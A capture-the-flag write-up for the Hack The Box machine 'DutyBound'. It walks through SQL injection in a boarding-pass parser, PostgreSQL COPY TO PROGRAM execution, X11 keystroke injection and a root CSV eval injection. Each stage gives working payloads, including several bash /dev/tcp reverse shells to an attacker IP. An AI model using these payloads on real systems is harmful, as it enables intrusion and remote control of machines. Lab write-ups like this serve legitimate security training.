# Hack The Box: DutyBound (Medium, Linux)

## Overview

Multi-stage Linux box. The chain is:

1. Enumerate the web app and reverse-engineer a strict IATA BCBP boarding-pass parser.
2. Find an error-based SQL injection in the audit-log endpoint.
3. Escalate SQLi to RCE via PostgreSQL `COPY ... TO PROGRAM` → shell as `postgres`.
4. Lateral move to `dutyfree-kiosk` by injecting keystrokes into an active X11 session.
5. Privilege escalate to `root` by abusing a writable CSV processed by a root systemd service with an unsafe `eval`.

Attacker VPN IP in examples: `10.10.15.163` (find yours with
`ip route get <target>`). Target IP is dynamic per spawn — substitute the current
one wherever `10.129.x.x` appears, and keep `airsnacks.htb` in `/etc/hosts`
pointed at it.

---

## Step 1 — Recon

Run a full TCP port scan:

```bash
nmap -Pn -n -p- --min-rate 1000 -T4 10.129.x.x
```

Expected open ports:

- `22/tcp` — OpenSSH 8.9p1
- `80/tcp` — Nginx (redirects to HTTPS)
- `443/tcp` — Nginx 1.18.0

Inspect the TLS certificate on 443 to recover the hostname `airsnacks.htb`, then add it to your hosts file:

```bash
echo "10.129.x.x airsnacks.htb" | sudo tee -a /etc/hosts
```

Browse to `https://airsnacks.htb` — a "Self-Service Checkout" web app for an airport store. Nothing else interesting surfaces from directory/service discovery.

---

## Step 2 — Map the Web App

The app lets you browse items, add to cart, and scan a boarding pass at checkout. The checkout flow records boarding-pass details in a sales audit log (for customs/VAT).

Read the frontend JS to find the API endpoints:

```bash
curl -k https://airsnacks.htb/static/app.js
```

Key endpoints:

- `POST /cart/add` — requires a valid session
- `POST /checkout/boarding-pass/verify` — accepts JSON with a `raw` parameter

Establish a session (cookie jar) by adding an item to the cart:

```bash
curl -k -c cookies.txt -X POST "https://airsnacks.htb/cart/add" \
  -H "Content-Type: application/json" \
  -d '{"sku": "SNK-NUTS"}'
```

---

## Step 3 — Bypass the BCBP Parser

The `/verify` endpoint requires a strictly formatted IATA BCBP string in `raw`. Iterate against the validation errors:

- `BCBP_ERR_FORMAT_CODE` — string must start with `M`
- `BCBP_ERR_NAME_FORMAT` — passenger name must be strictly formatted/padded
- `BCBP_ERR_CONDITIONAL_REQUIRED` — conditional data section missing

The format has a Mandatory section, a Unique Conditional section, a Repeated
section, and an Airline Individual Use section. Every structured sub-block is
prefixed with a 2-char HEX length indicator, so if you change any field you must
recompute the enclosing length(s). Hand-counting is error-prone (a missing
passenger-description field shifts everything and produces errors like
`item 6 not hex: 'WW'`), so use a builder that computes the lengths for you.

Save this as `bcbp_build.py`:

```python
#!/usr/bin/env python3
"""BCBP builder for airsnacks.htb — auto-computes all hex length indicators."""

def pad(value, width, right=False):
    value = str(value)
    if len(value) > width:
        raise ValueError(f"{value!r} longer than width {width}")
    return value.rjust(width) if right else value.ljust(width)

def hex2(n):
    if n > 0xFF:
        raise ValueError(f"length {n} does not fit in 2 hex chars")
    return format(n, "02X")

MANDATORY = [
    ("M", 1), ("1", 1), ("DOE/JOHN", 20), ("E", 1), ("ABC123", 7),
    ("YUL", 3), ("FRA", 3), ("AC", 3), ("0834", 5), ("226", 3),
    ("Y", 1), ("001A", 4), ("0025", 5), ("1", 1),
]
UNIQUE_FIELDS = [
    ("1", 1), ("W", 1), ("W", 1), ("6230", 4), ("B", 1), ("AC", 3),
]
REPEATED_FIELDS = [("001", 3)]

def build(airline_individual_use=""):
    mandatory = "".join(pad(v, w) for v, w in MANDATORY)
    unique = "".join(pad(v, w) for v, w in UNIQUE_FIELDS)
    repeated = "".join(pad(v, w) for v, w in REPEATED_FIELDS)
    unique_block = ">8" + hex2(len(unique)) + unique
    repeated_block = hex2(len(repeated)) + repeated
    aiu_block = hex2(len(airline_individual_use)) + airline_individual_use
    conditional = unique_block + repeated_block + aiu_block
    return mandatory + hex2(len(conditional)) + conditional

if __name__ == "__main__":
    import sys
    print(build(sys.argv[1] if len(sys.argv) > 1 else ""))
```

Verified baseline string produced by the builder:

```
M1DOE/JOHN            EABC123 YULFRAAC 0834 226Y001A0025 116>80B1WW6230BAC 0300100
```

Note the unique block is `>80B1WW...` — the leading `1` is the passenger-
description field. Omitting it was what caused the `item 6 not hex: 'WW'` error.

Establish a cart session, then send the baseline:

```bash
curl -sk -c cookies.txt -X POST "https://airsnacks.htb/cart/add" \
  -H "Content-Type: application/json" -d '{"sku": "SNK-NUTS"}'

RAW=$(python3 bcbp_build.py)
curl -sk -b cookies.txt -c cookies.txt -X POST \
  "https://airsnacks.htb/checkout/boarding-pass/verify" \
  -H "Content-Type: application/json" \
  -d "$(printf '{"raw": "%s"}' "$RAW")"
```

A `200 OK` returns an `audit_ref` and an `eligibility_token` (JWT), confirming the
parser is satisfied. (`CART_EMPTY` means you need to re-add an item first.)

---

## Step 4 — Confirm SQL Injection

The `airline_individual_use` field is the injection point — it is concatenated
into an `INSERT` for the audit log. Send a single quote in that field:

```bash
RAW=$(python3 bcbp_build.py "x'")
curl -sk -b cookies.txt -c cookies.txt -X POST \
  "https://airsnacks.htb/checkout/boarding-pass/verify" \
  -H "Content-Type: application/json" \
  -d "$(printf '{"raw": "%s"}' "$RAW")"
```

Result: `500` with a PostgreSQL error that leaks the query, e.g.:

```
unterminated quoted string at or near "'02x'')"
LINE 1: ...'YUL', 'FRA', '', '', 84, '02x'')
```

Key insight: the inserted value is `'<hexlen><your-text>'` and the row ends with
`')`. So the value is a quoted string literal followed by a closing paren — this
is an INSERT, not a SELECT, so boolean `AND` injection does NOT form valid SQL
("syntax error at end of input"). Use a **stacked query** instead: close the
string and paren, add a statement, comment out the trailing `')`:

```
'); <statement>;-- 
```

Oracle note: time-based inference is NOT observable here (a stacked `pg_sleep`
returns 200 without delay). However, **errors in stacked statements DO propagate**
(e.g. `SELECT 1/0` → `division by zero`, HTTP 500). So the working oracle is
error-based: 500 = TRUE, 200 = FALSE.

Confirm the role's privileges with the error oracle:

```bash
# 500 if the role is a member of pg_execute_server_program
RAW=$(python3 bcbp_build.py "x'); SELECT CASE WHEN pg_has_role(current_user,'pg_execute_server_program','USAGE') THEN 1/0 ELSE 1 END;-- ")
# ...send as above...

# 500 if the role is superuser
RAW=$(python3 bcbp_build.py "x'); SELECT CASE WHEN (SELECT usesuper FROM pg_user WHERE usename=current_user) THEN 1/0 ELSE 1 END;-- ")
```

On this box both return 500 — the role has `pg_execute_server_program` and is
effectively superuser, so `COPY ... TO PROGRAM` RCE is viable.

---

## Step 5 — RCE as `postgres`

Use `COPY ... TO PROGRAM` to run OS commands. Start a listener:

```bash
nc -lvnp 4444
```

Build and send the payload from Python to avoid shell quote-escaping problems
(the inner double quotes in `bash -c "..."` get mangled by the shell otherwise):

```python
#!/usr/bin/env python3
import requests, urllib3, sys
urllib3.disable_warnings()
from bcbp_build import build

LHOST, LPORT = "10.10.15.163", 4444   # your VPN IP (ip route get <target>)
BASE = "https://airsnacks.htb"

payload = f"""x'); COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1"';-- """
raw = build(payload)

s = requests.Session(); s.verify = False
s.post(f"{BASE}/cart/add", json={"sku": "SNK-NUTS"})
try:
    r = s.post(f"{BASE}/checkout/boarding-pass/verify", json={"raw": raw}, timeout=10)
    print(r.status_code, r.text[:200])
except requests.exceptions.Timeout:
    print("timed out — shell likely connected")
```

The request hangs/times out because the server blocks on the spawned process —
that is the signal the shell connected. The listener on `4444` catches a shell as
`postgres`. Stabilize it:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then locally:  stty raw -echo; fg
export TERM=xterm
```

---

## Step 6 — Lateral Movement to `dutyfree-kiosk` via X11

As `postgres`, enumerate the active desktop session:

```bash
ps aux | grep -Ei 'xterm|openbox|firefox|Xorg' | grep -v grep
ls -la /tmp/.X11-unix/
```

Findings on this box:

- `root` runs `Xorg :0 vt7 -nolisten tcp -auth /tmp/serverauth.XXXX`.
- `dutyfree-kiosk` runs `openbox` and `firefox --kiosk https://airsnacks.htb` on tty7.
- The display socket `/tmp/.X11-unix/X0` is world-accessible (`srwxrwxrwx`).

The X auth cookie (`/tmp/serverauth.XXXX`) is `-rw-------` owned by
`dutyfree-kiosk`, so `postgres` cannot read it. However, the server does **not**
enforce the cookie for local unix-socket connections here — you can connect to
`:0` with no `XAUTHORITY` at all. Confirm:

```bash
export DISPLAY=:0
unset XAUTHORITY
xset q                       # succeeds -> display is open
python3 -c 'import Xlib.display; print(Xlib.display.Display().get_display_name())'
```

`python3-xlib` is already installed on the target. Find the terminal keybind in
the Openbox config:

```bash
grep -iE 'keybind key|<command>' /etc/xdg/openbox/rc.xml
```

This reveals `<keybind key="C-A-t">...<command>xterm</command>` — Ctrl+Alt+T
launches `xterm`, and `/usr/bin/xterm` exists.

Start a listener for the kiosk shell:

```bash
nc -lvnp 4445
```

Inject keystrokes via XTEST: press Ctrl+Alt+T to open xterm, type a reverse shell
and press Enter. Note the target shell is not a TTY, so a heredoc will break —
use a single flat `python3 -c` one-liner instead (adjust the LHOST):

```bash
python3 -c 'import os,time;os.environ["DISPLAY"]=":0";os.environ.pop("XAUTHORITY",None);from Xlib import X,XK,display;from Xlib.ext import xtest;d=display.Display();f=lambda e,s:(xtest.fake_input(d,e,d.keysym_to_keycode(s)),d.sync());pr=lambda s:f(X.KeyPress,s);re=lambda s:f(X.KeyRelease,s);tap=lambda s:(pr(s),time.sleep(.03),re(s),time.sleep(.04));sk=lambda c:(XK.XK_space if c==" " else (XK.string_to_keysym(c) or ord(c)));ty=lambda c:((pr(XK.XK_Shift_L) if (c.isupper() or c in "~!@#$%^&*()_+{}|:\"<>?") else 0),tap(sk(c)),(re(XK.XK_Shift_L) if (c.isupper() or c in "~!@#$%^&*()_+{}|:\"<>?") else 0),time.sleep(.02));[None for _ in (pr(XK.XK_Control_L),pr(XK.XK_Alt_L),tap(XK.XK_t),re(XK.XK_Alt_L),re(XK.XK_Control_L),time.sleep(2))];[ty(c) for c in "bash -i >& /dev/tcp/10.10.15.163/4445 0>&1"];tap(XK.XK_Return)'
```

The listener on `4445` catches a shell as `dutyfree-kiosk`. Read the user flag:

```bash
cat /home/dutyfree-kiosk/user.txt
```

---

## Step 7 — Privilege Escalation to `root`

As `dutyfree-kiosk`, check group membership and the target file:

```bash
id                                      # member of pos-ops (gid 1001)
ls -la /opt/vrs/data/duty-rates.csv     # -rw-rw-r-- root pos-ops  -> group writable
cat /opt/vrs/data/duty-rates.csv
```

The CSV is writable by the `pos-ops` group. Identify the units watching it:

```bash
cat /etc/systemd/system/vrs-duty-apply.path
cat /etc/systemd/system/vrs-duty-apply.service
cat /opt/vrs/bin/apply-duty-rates.sh
```

`vrs-duty-apply.path` watches `PathModified=/opt/vrs/data/duty-rates.csv` and
triggers `vrs-duty-apply.service`, a `oneshot` that runs
`/opt/vrs/bin/apply-duty-rates.sh` as `root` (no `User=`).

The script (key parts):

```bash
#!/bin/bash
set -euo pipefail
RATES="/opt/vrs/data/duty-rates.csv"
[ -s "$RATES" ] || exit 0

lineno=0
while IFS=, read -r tax_class duty_pct vat_pct; do
    (( ++lineno ))
    if [[ -z "$tax_class" || -z "$duty_pct" || -z "$vat_pct" ]]; then
        echo "line $lineno: missing field" >&2; exit 1
    fi
    if ! [[ "$duty_pct" =~ ^[0-9]+$ && "$vat_pct" =~ ^[0-9]+$ ]]; then
        echo "line $lineno: rate must be numeric" >&2; exit 1
    fi
    eval "${tax_class}=${duty_pct}"          # <-- tax_class is NOT validated
done < "$RATES"

for req in SPIRITS WINE BEER SNACKS CONFECTIONERY; do
    if [[ -z "${!req:-}" ]]; then
        echo "required category ${req} not in file" >&2; exit 1
    fi
done
# ... psql COPY + systemctl restart ...
```

Constraints that the payload MUST satisfy (this is why the naive payload fails):

- Each row is split on commas into exactly `tax_class,duty_pct,vat_pct`. A row
  with no commas lands entirely in `tax_class`, leaving fields 2/3 empty → the
  "missing field" check exits via `set -e` **before** `eval` runs. So the
  malicious row still needs three comma-separated fields.
- `duty_pct` and `vat_pct` must be `^[0-9]+$`. The injected command therefore
  **cannot contain commas** (they would create extra fields) and must live in
  `tax_class`, with fields 2/3 kept numeric.
- `set -euo pipefail` aborts on any non-zero command, so background the reverse
  shell with `&` to keep the loop's exit status clean and non-blocking.
- The required categories must still be defined, so include valid rows for
  SPIRITS/WINE/BEER/SNACKS/CONFECTIONERY.

`eval "${tax_class}=${duty_pct}"` with `tax_class = x=1;bash -c "..." &#` runs:

```
x=1; bash -c "..." & #=20
```

The `#` comments out the trailing `=${duty_pct}`. To avoid commas/quoting issues
inside the command, base64-encode the reverse shell and decode it inline (the
base64 alphabet contains no commas or spaces):

```bash
# reverse shell: bash -i >& /dev/tcp/10.10.15.163/5555 0>&1
# base64:        YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4xNjMvNTU1NSAwPiYx
```

Start a listener:

```bash
nc -lvnp 5555
```

Overwrite the CSV in one write (the `>` redirect triggers `PathModified`). The
first row carries the payload; the rest keep the required categories valid:

```bash
printf '%s\n' \
  'x=1;bash -c "$(echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4xNjMvNTU1NSAwPiYx|base64 -d)" &#,20,20' \
  'WINE,25,20' 'BEER,25,20' 'SNACKS,20,20' 'CONFECTIONERY,20,20' 'SPIRITS,45,20' \
  > /opt/vrs/data/duty-rates.csv
```

If the unit does not fire immediately, nudge the mtime:

```bash
touch /opt/vrs/data/duty-rates.csv
```

The root service evals the payload, the backgrounded reverse shell connects back,
and the listener on `5555` receives a `root` shell. Read the root flag:

```bash
cat /root/root.txt
```

If the service errors instead, inspect it:

```bash
systemctl status vrs-duty-apply.service
journalctl -u vrs-duty-apply.service -n 20
```

---

## Remediation

1. **Parameterized queries:** never build SQL via string interpolation; treat the BCBP airline-use field strictly as data.
2. **Least privilege:** the web app's PostgreSQL login role should not hold
   `pg_execute_server_program` or superuser (both were present on this box).
3. **Desktop session isolation:** service accounts like `postgres` must not reach active X11 sockets (prevents XTEST injection).
4. **No unsafe `eval`:** parse CSV fields safely and validate against strict allowlists.
5. **File permissions:** files consumed by root services should be read-only to lower-privileged users/groups.
